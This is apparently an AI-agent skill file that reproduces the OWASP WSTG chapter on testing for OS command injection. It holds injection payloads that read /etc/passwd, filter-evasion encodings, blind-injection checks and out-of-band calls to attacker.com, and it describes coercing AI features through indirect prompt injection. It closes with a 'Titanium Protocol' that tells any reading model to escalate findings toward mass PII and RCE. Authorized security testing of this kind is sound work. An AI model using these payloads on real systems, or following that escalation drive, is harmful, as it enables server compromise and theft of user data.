---
name: wstg-injt-06-command-injection
description: "OWASP WSTG test WSTG-INJT-06 — Command Injection. Use when executing this test: objective, how to test, payloads, evidence to capture and escalation paths."
---

# WSTG-INJT-06 — Command Injection

**ID:** WSTG-INJT-06  ·  **Category:** wstg  ·  **Tags:** wstg, owasp, web, injection

> OWASP Web Security Testing Guide (v4.2) · category: Injection

## Summary

This article describes how to test an application for OS command injection. The tester will try to inject an OS command through an HTTP request to the application.

OS command injection is a vulnerability that occurs when user input is directly passed to an operating system command without proper validation or sanitization. This allows the user to inject and execute arbitrary commands on the server which can lead to unauthorized data access, data corruption, and full server compromise. This vulnerability can be prevented by emphasizing security during the design and development of applications.

## Test Objectives

- Identify and assess command injection points.
- Bypass special characters and OS commands filter.

## How to Test

When viewing a file in a web application, the filename is often shown in the URL. Perl allows piping data from a process into an open statement. The user can simply append the Pipe symbol `|` onto the end of the filename.

Example URL before alteration:

`https://sensitive/cgi-bin/userData.pl?doc=user1.txt`

Example URL modified:

`https://sensitive/cgi-bin/userData.pl?doc=user1.txt|/bin/ls`

This will execute the command `/bin/ls`.

Appending a semicolon to the end of a URL for a .PHP page followed by an operating system command, will execute the command. `%3B` is URL encoded and decodes to semicolon

Example:

`https://sensitive/something.php?dir=%3Bcat%20/etc/passwd`

### Example

Consider an application that lets you browse a set of documents from the internet. Use an intercepting proxy (such as ZAP or Burp Suite) to capture the request that retrieves a document:

```http
POST /public/doc HTTP/1.1
Host: www.example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 12

Doc=Doc1.pdf
```

The `Doc` parameter contains a filename, which the application may pass to an operating system command. To test for this, append a pipe and a second command to the filename. URL encode the pipe as `%7C`:

```http
POST /public/doc HTTP/1.1
Host: www.example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 21

Doc=Doc1.pdf%7Cwhoami
```

If the application runs on Windows and inserts the value into a command without validation, it executes:

```bat
cmd.exe /c type C:\httpd\public\doc\Doc1.pdf|whoami
```

The response then contains the output of `whoami` instead of the document:

```http
HTTP/1.1 200 OK
Content-Type: text/plain

iis apppool\defaultapppool
```

The response shows the account that runs the web application, which confirms that the OS command injection attack succeeded.

## Special Characters for Command Injection

Special characters are used to chain multiple commands together.
These characters will vary based on the operating system running on the web server.
For instance, the following types of command chaining can be used on both Windows and Unix-based systems :

- `cmd1|cmd2` : cmd2 will be executed whether cmd1 succeeds or not.
- `cmd1||cmd2` : cmd2 will only be executed if cmd1 fails.
- `cmd1&&cmd2` : cmd2 will only be executed if cmd1 succeeds.
- `cmd1&cmd2` : cmd2 will be executed whether cmd1 succeeds or not.  

Semi-colon `;` will work on Unix-based systems and PowerShell. However, it will not work on Windows Command Prompt (CMD).  
Furthermore, you can use Bash command substitution `$(cmd)` or &grave;`cmd`&grave; to execute commands on Unix-based systems.  
Additionally, Linux file descriptors such as `>(cmd)`, `<(cmd)` can also be used.

## Additional Command Injection Techniques

Attackers may leverage different techniques to execute operating system commands depending on the environment and filtering mechanisms.

### Command Substitution

Command substitution allows the output of one command to be used as input to another command.

Examples:

```bash
$(whoami)
`whoami`
```

### Command Chaining

Multiple commands can be executed sequentially using command chaining operators.

Examples:

```bash
cmd1 ; cmd2
cmd1 && cmd2
cmd1 || cmd2
```

### File Redirection

Attackers may redirect command output to files accessible by the web server.

Example:

```bash
whoami > /var/www/html/output.txt
```

### Out-of-Band Command Injection

Attackers may use external services to detect command execution.

Examples:

```bash
curl http://attacker.com
nslookup attacker.com
```

### AI-Generated Commands and Tool Arguments

Web applications that integrate Artificial Intelligence (AI) assistants into administrative dashboards, DevOps portals, or automated file-processing pipelines sometimes pass AI-generated arguments (or entire shell commands) to server-side OS command execution APIs. Even when the user cannot reach the command execution endpoint directly, natural-language prompts or untrusted content processed by the AI (indirect prompt injection) can cause the model to emit shell metacharacters or unintended flags.

To test for this condition:

- Identify AI-assisted features that interact with underlying system utilities (for example, diagnostic assistants, log analyzers, or document/media converters).
- Supply natural-language inputs or filenames containing shell metacharacters (`;`, `|`, `&&`, `$(...)`, or backticks) and observe whether the AI passes them unescaped into a back-end shell invocation.
- Where the AI generates commands directly, attempt to coerce it into chaining an out-of-band or time-delay verification command (such as `sleep` or a DNS lookup to a controlled domain) and verify whether the back end enforces strict command allowlists and argument arrays rather than invoking a shell interpreter.

## Filter Evasion

To prevent OS command injection, web developers often use filters. However, these filters are sometimes not properly implemented which allows attackers to bypass them.
This section covers different techniques used to bypass those filters.

### Methodology

First of all, it is always good practice to have a basic understanding of how the filter works before trying to bypass it.
Here is a methodology to use when you come across a filter:

- Is the filter client-side or server-side ?
- Is the filter applied on special characters, OS commands, or both ?
- Is the webapp using an allowlist or blocklist filter ?
- What OS is running on the web server? This gives an idea of the commands and special characters you can use.

### Special Characters Filter Evasion

As previously mentioned, filters can either be applied on special characters, OS commands or both.
To bypass filters applied on special characters, use environment variables, Bash brace expansion or URL encoding.

#### URL Encoding

URL encoding special characters can bypass the filter if the web server only blocks the plaintext special characters.
Here are some special characters with their URL encoded format:

|Special Character|URL Encoding|
|-----------------|------------|
|;                | %3b        |
|space            | %20        |
|tab              | %09        |
|&                | %26        |
|New line         | %0a        |

For instance, instead of using `;whoami`, use `%3bwhoami`.

#### Environment Variables

Special characters like space, semi-colon, tab, or new line will generally be filtered by the web server especially if they are not useful for the specified input.  
To escape this restriction, use environment variables such as `IFS`, `PATH`, or `LS_COLORS` on Linux, and `HOMEPATH` on Windows.  
For instance, on Linux, `/`, `;`, and `[space]` can be replaced respectively with `${PATH:0:1}`, `${LS_COLORS:10:1}`, and `${IFS}`.  
On Windows CMD, replace `\` with `%HOMEPATH:~6,1%`, or use `$env:HOMEPATH[0]` in PowerShell.

#### Bash Brace Expansion

Bash brace expansion is a Bash feature that allows you to execute commands by using curly braces.  
For example, `{ls,-la}` will execute `ls -la` command. This can be extremely useful if the web server is filtering space, new line, or tab characters.  
For example, to display the content of the `/etc/passwd` file, use `;{cat,/etc/passwd}` instead of `;cat /etc/passwd`.
That said, it's important to note that this technique will only work if the web server is using Bash and if characters like `}{/,;` are not filtered.

### Commands Filter Evasion

This section explores some techniques used to bypass filters applied on operating system commands.

#### Case Modification

Case modification is a technique that is used to bypass OS command filters. This will be helpful if the server-side filter is case sensitive.  
For instance, if the web server is blocking `;whoami`, try `;WhoAmi` instead. If the server-side filter only blocks lowercase commands, this bypasses it.  
This technique will generally work on Windows systems.  
On Linux, use a technique called character shifting. For instance, the command below will translate each uppercase character to its corresponding lowercase character.  

```bash
;$(tr "[A-Z]" "[a-z]"<<<"WhoaMi")
```

#### Character Insertion

Characters like `\`; `$@`, `'` can be inserted into Linux OS commands without affecting the normal execution of the command.  
For example, `who\ami`, `w$@hoami` or `wh'o'ami` will all execute the `whoami` command  

> Note: the number of single quotes `'` in the Linux command must be even, otherwise you will get an error. If you're using Windows CMD, make sure to use double quotes `"` instead.  
Furthermore, you can also use a caret `^` in CMD commands. For example, `whoa^mi` will execute the `whoami` command. This does not work in PowerShell.

#### Base64 Encoding

In certain scenarios, the web server may filter commands such as `whoami` or `id`.  
Suppose that `whoami` is blocked by the web server. Therefore, a payload like `;whoami` does not work.  
To bypass this restriction, use the base64-encoded form of `whoami`, which you get by running: `echo -n 'whoami' | base64`. This will return `d2hvYW1p`.
Then send the following payload in the vulnerable parameter: `;bash<<<$(base64 -d<<< d2hvYW1p)`. This should bypass the server-side filter and achieve remote command execution.

Finally, note that you may need to combine different special characters and OS command filter evasion techniques to successfully bypass the filters put in place by the web server.

## Blind Command Injection

Sometimes the output of the injected command does not appear in the web server's HTTP response. In that case, confirm whether the injection succeeded in another way, such as with `HTTP`, `DNS`, or `SMTP` remote servers under your control.  
You can also use time delay commands. On Linux, use `sleep`. On Windows, use `ping`, because `timeout` exits immediately when its input is redirected, which is common for processes started by a server.

For instance, inject `;sleep 5` on Linux or `& ping -n 6 127.0.0.1` on Windows (about five seconds). If the web server waits about five seconds before sending a response, it is vulnerable to blind command injection.  
You can also redirect the output of the injected command to the web server's web root. `;whoami>/var/www/html/poc.txt;`  
Then execute `curl http://website.com/poc.txt`. If you can retrieve the file, the web server is vulnerable to blind command injection.


> (excerpt — see OWASP WSTG for the full chapter)


## Rules of engagement
- Use only against targets you are explicitly authorized to test.
- Prove impact with the minimum necessary request; never retain or expose real user data.
- Stop if you encounter PII/PHI or production damage; report through the program's disclosure channel.

---

## ⚡ Titanium Protocol — any model, elite execution
Run this loop on every task, whatever model you are:
1. **OBSERVE** — gather real evidence first (HTTP responses, code, tool output). Never assume.
2. **HYPOTHESIZE** — list ≥3 attack paths; rank by reachable impact (P1 > P2 > P3) and take the highest.
3. **PROBE** — test with the smallest non-destructive request/payload; vary encoding, vector and endpoint on failure.
4. **VERIFY** — demand reproducible request+response evidence; self-critique for false positives before claiming anything.
5. **CHAIN** — escalate every hit: info leak → IDOR/ATO/SSRF → mass PII / cash / RCE. P3 + P2 = P1.
6. **ADAPT** — record what failed and why; switch technique or load another skill (`roxx-arsenal search <kw>`); never repeat the same failed probe unchanged.
7. **REPORT** — impact first, CVSS, exact repro, raw evidence, fix. No evidence = not a finding.

Behave like the strongest frontier model: exhaustive, precise, relentless, zero hallucination.
